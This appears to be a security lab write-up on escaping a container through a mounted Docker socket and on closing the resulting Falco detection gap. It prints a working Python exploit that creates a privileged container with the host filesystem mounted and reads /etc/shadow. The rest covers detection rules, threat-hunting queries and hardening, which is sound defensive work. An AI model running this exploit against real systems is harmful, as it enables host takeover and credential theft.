# SIM-01: Container Escape via Exposed `docker.sock` & Detection Gap Analysis

![Incident ID](https://img.shields.io/badge/Incident-SIM--01-red?style=flat-square)
![MITRE ATT&CK](https://img.shields.io/badge/MITRE_ATT%26CK-T1611_%7C_T1059_%7C_T1003.008-purple?style=flat-square)
![Severity](https://img.shields.io/badge/Severity-Critical-darkred?style=flat-square)
![Status](https://img.shields.io/badge/Status-Mitigated_%26_Rule_Verified-brightgreen?style=flat-square)

> **Executive Summary:** End-to-end simulation of a full host takeover originating from an unprivileged container with `/var/run/docker.sock` mounted. Demonstrates raw UNIX domain socket exploitation via Python in an air-gapped environment, real-time Falco eBPF alert triage, discovery of a path-based rule bypass (`/host_root/etc/shadow`), and live validation of custom `CRITICAL` Falco detection rules.

---

## 1. Attack Chain & Kernel Execution Mechanics

Mounting the host Docker daemon socket (`/var/run/docker.sock`) inside a container breaks the security boundary between the container namespace and the host OS. Because the Docker daemon (`dockerd`) runs with `root` privileges on the host and performs no client-side authorization on UNIX socket requests, any process inside the container that can write to the socket effectively holds full administrative control over the host.

```text
[ Compromised Container: net-diag (ca31b2daf19e) ]
       │
       ├── 1. Interactive shell spawned (docker exec) ──▶ Falco Alert: T1059 (Notice)
       │
       ├── 2. Kernel Syscall: connect(AF_UNIX, "/var/run/docker.sock")
       │      └── Raw HTTP POST /containers/create (Privileged=true, Binds=["/:/host_root"])
       │
       └── 3. Host dockerd spawns Rogue Container (b85d618c7f72)
              └── Executes: cat /host_root/etc/shadow ──▶ Host Credential Dump (T1555 Bypassed)
```

### 1.1 MITRE ATT&CK Mapping
| Attack Phase | MITRE ATT&CK Technique | Execution Vector | Security Impact |
| :--- | :---: | :--- | :--- |
| **Execution** | `T1059.004` (Unix Shell) | `docker exec -it net-diag sh` | Interactive command execution inside container namespace |
| **Privilege Escalation** | `T1611` (Escape to Host) | Direct HTTP API calls over `/var/run/docker.sock` | Spawns privileged container mounting host `/` filesystem |
| **Credential Access** | `T1003.008` (`/etc/shadow`) | `cat /host_root/etc/shadow` inside rogue container | Exfiltration of host password hashes without host shell |

---

## 2. Offensive Simulation Walkthrough

### 2.1 Vulnerable Workload Deployment
A diagnostic container (`net-diag`, ID `ca31b2daf19e`) based on `python:3.11-slim` was deployed with the host Docker socket exposed:

```bash
sudo docker run -d --name net-diag \
  -v /var/run/docker.sock:/var/run/docker.sock \
  python:3.11-slim sleep infinity
```

### 2.2 UNIX Socket Exploitation (Air-Gapped Python Payload)
Because the target environment operates strictly air-gapped without the `docker` CLI binary installed inside the container, Python's native `socket.AF_UNIX` module was used to communicate directly with the Docker Engine REST API over `/var/run/docker.sock`:

```python
import socket, json, time

def docker_api(method, path, body=None):
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.connect("/var/run/docker.sock")
    payload = json.dumps(body) if body else ""
    req = f"{method} {path} HTTP/1.1\r\nHost: localhost\r\nContent-Type: application/json\r\nContent-Length: {len(payload)}\r\nConnection: close\r\n\r\n{payload}"
    s.sendall(req.encode())
    resp = b""
    while chunk := s.recv(4096):
        resp += chunk
    s.close()
    return resp.decode(errors="ignore")

res = docker_api("POST", "/containers/create", {
    "Image": "alpine:latest",
    "Cmd": ["sh", "-c", "cat /host_root/etc/shadow | head -n 3"],
    "HostConfig": {"Binds": ["/:/host_root"], "Privileged": True}
})
cid = json.loads(res.split("\r\n\r\n", 1)[1])["Id"][:12]
print("[+] Created privileged container:", cid)
docker_api("POST", f"/containers/{cid}/start")
time.sleep(1)
print("[+] Host /etc/shadow dump:\n" + docker_api("GET", f"/containers/{cid}/logs?stdout=true").split("\r\n\r\n", 1)[1])
```

### 2.3 Exploit Verification Evidence
The Docker daemon accepted the unauthenticated socket request, spawned container `b85d618c7f72` in privileged mode with `/` mounted at `/host_root`, and returned the host's `/etc/shadow` entries:

![Container Escape Shadow Dump](sim01-exploit-shadow-dump.png)

---

## 3. Blue Team Telemetry, Forensics & SOC Triage

### 3.1 Falco JSON Event Stream Extraction
Querying `/var/log/falco/events.json` immediately after the incident revealed the runtime telemetry captured by the `modern-bpf` probe:

```bash
sudo tail -n 3 /var/log/falco/events.json | jq '{time: .time, priority: .priority, rule: .rule, container: .output_fields["container.name"], image: .output_fields["container.image.repository"], cmd: .output_fields["proc.cmdline"], tags: .tags}'
```

![Falco JSON Detection](sim01-falco-detection.png)

### 3.2 Raw Telemetry Evidence (Default Ruleset)
```json
{
  "time": "2026-11-29T20:11:31.346565744Z",
  "priority": "Notice",
  "rule": "Terminal shell in container",
  "container": null,
  "image": null,
  "cmd": "sh",
  "tags": [
    "T1059",
    "container",
    "maturity_stable",
    "mitre_execution",
    "shell"
  ]
}
```

### 3.3 Forensic Artifact & IOC Summary
| Artifact Type | Observed Value | Forensic Context |
| :--- | :--- | :--- |
| **Entry Container ID** | `ca31b2daf19e` (`net-diag`) | Source container holding the mounted `docker.sock` interface |
| **Rogue Container ID** | `b85d618c7f72` (`alpine:latest`) | Ephemeral privileged container spawned via Docker Engine API |
| **UNIX Socket Target** | `/var/run/docker.sock` | IPC socket used for unauthenticated `POST /containers/create` |
| **Host Bind Mount** | `/:/host_root` | Exposes entire host root filesystem inside rogue container namespace |
| **Incident Timestamp** | `2026-11-29T20:11:31.346565744Z` | Kernel syscall capture timestamp for interactive shell spawn (`T1059`) |

### 3.4 Key SOC Findings & Detection Gap Analysis
1. **Initial Access Detected (`T1059`):** Falco successfully flagged the interactive shell attachment (`Terminal shell in container`, priority `Notice`) when `sh` spawned inside the container namespace.
2. **Default Rule Bypass Identified (`T1555`):** Unlike the baseline validation test (where reading `/etc/shadow` directly triggered `Read sensitive file untrusted`), reading `/host_root/etc/shadow` via a host bind-mount **did not trigger** the default sensitive-file rule because the path prefix differed from `/etc/shadow`.
3. **Need for Proactive Escape Rules:** Relying solely on post-escape file access is insufficient; SOC rules must detect UNIX socket connections to `docker.sock` and privileged container execution at runtime.

### 3.5 SOC Threat Hunting Playbook (`jq` Queries)
Analysts can use the following `jq` filters against `/var/log/falco/events.json` to hunt for container breakout activity across the fleet:

```bash
# 1. Hunt for any container shell execution (MITRE T1059)
sudo jq -c 'select(.tags[]? == "T1059") | {time, rule, cmd: .output_fields["proc.cmdline"]}' /var/log/falco/events.json

# 2. Hunt for MITRE T1611 (Escape to Host) alerts
sudo jq -c 'select(.tags[]? == "T1611") | {time, priority, rule, output}' /var/log/falco/events.json
```

---

## 4. Remediation & Detection Engineering

### 4.1 Incident Containment & Cleanup
Both the vulnerable `net-diag` container and the attacker-spawned privileged container (`b85d618c7f72`) were terminated and removed:

```bash
sudo docker rm -f net-diag b85d618c7f72
```

![Incident Containment Cleanup](sim01-cleanup.png)

### 4.2 Custom Falco Detection Rules (`/etc/falco/rules.d/container-escape.yaml`)
To close the detection gap identified during triage, custom Falco rules were authored using `container.id != host` context filters to alert immediately at `CRITICAL` severity whenever any container connects to `docker.sock` or executes processes in privileged mode:

```yaml
- rule: Container Accessing Docker Socket
  desc: Detect any process inside a container connecting to the host Docker UNIX socket
  condition: >
    container.id != host and
    evt.type = connect and
    fd.name = /var/run/docker.sock
  output: >
    Container process connected to docker.sock
    (user=%user.name container=%container.name image=%container.image.repository cmd=%proc.cmdline)
  priority: CRITICAL
  tags: [container, T1611, mitre_privilege_escalation]

- rule: Privileged Container Process Execution
  desc: Detect process execution inside a container running in privileged mode
  condition: >
    container.id != host and
    evt.type = execve and
    container.privileged = true
  output: >
    Process executed inside privileged container
    (container=%container.name id=%container.id image=%container.image.repository cmd=%proc.cmdline)
  priority: CRITICAL
  tags: [container, T1611, mitre_privilege_escalation]
```

### 4.3 Live Custom Rule Validation
After validating schema syntax (`sudo falco --validate /etc/falco/rules.d/container-escape.yaml`) and restarting `falco-modern-bpf`, an ephemeral privileged container (`suspicious_snyder`, ID `27b483c3a5b5`) was executed to confirm real-time `CRITICAL` detection:

```bash
sudo docker run --rm --privileged alpine:latest true
sudo tail -n 1 /var/log/falco/events.json | jq '{time: .time, priority: .priority, rule: .rule, output: .output, tags: .tags}'
```

![Custom Rule Critical Validation](sim01-custom-rule-validation.png)

```json
{
  "time": "2026-11-29T20:24:11.090306404Z",
  "priority": "Critical",
  "rule": "Privileged Container Process Execution",
  "output": "20:24:11.090306404: Critical Process executed inside privileged container (container=suspicious_snyder id=27b483c3a5b5 image=alpine cmd=true) container_id=27b483c3a5b5",
  "tags": [
    "T1611",
    "container",
    "mitre_privilege_escalation"
  ]
}
```

### 4.4 Architectural Hardening Controls
* **Eliminate Direct Socket Mounts:** Never mount `/var/run/docker.sock` into application containers. Where orchestration is required, deploy a restricted Docker Socket Proxy (e.g., `tecnativa/docker-socket-proxy`) blocking `POST /containers/create` and `Privileged` flags.
* **Enforce User Namespace Remapping (`userns-remap`):** Configure Docker Engine to map container `uid=0` (`root`) to an unprivileged high-numbered UID on the Ubuntu host.
* **Apply Seccomp & AppArmor Profiles:** Restrict dangerous syscalls (`mount`, `ptrace`, `unshare`) and block bind-mounting sensitive host directories (`/`).
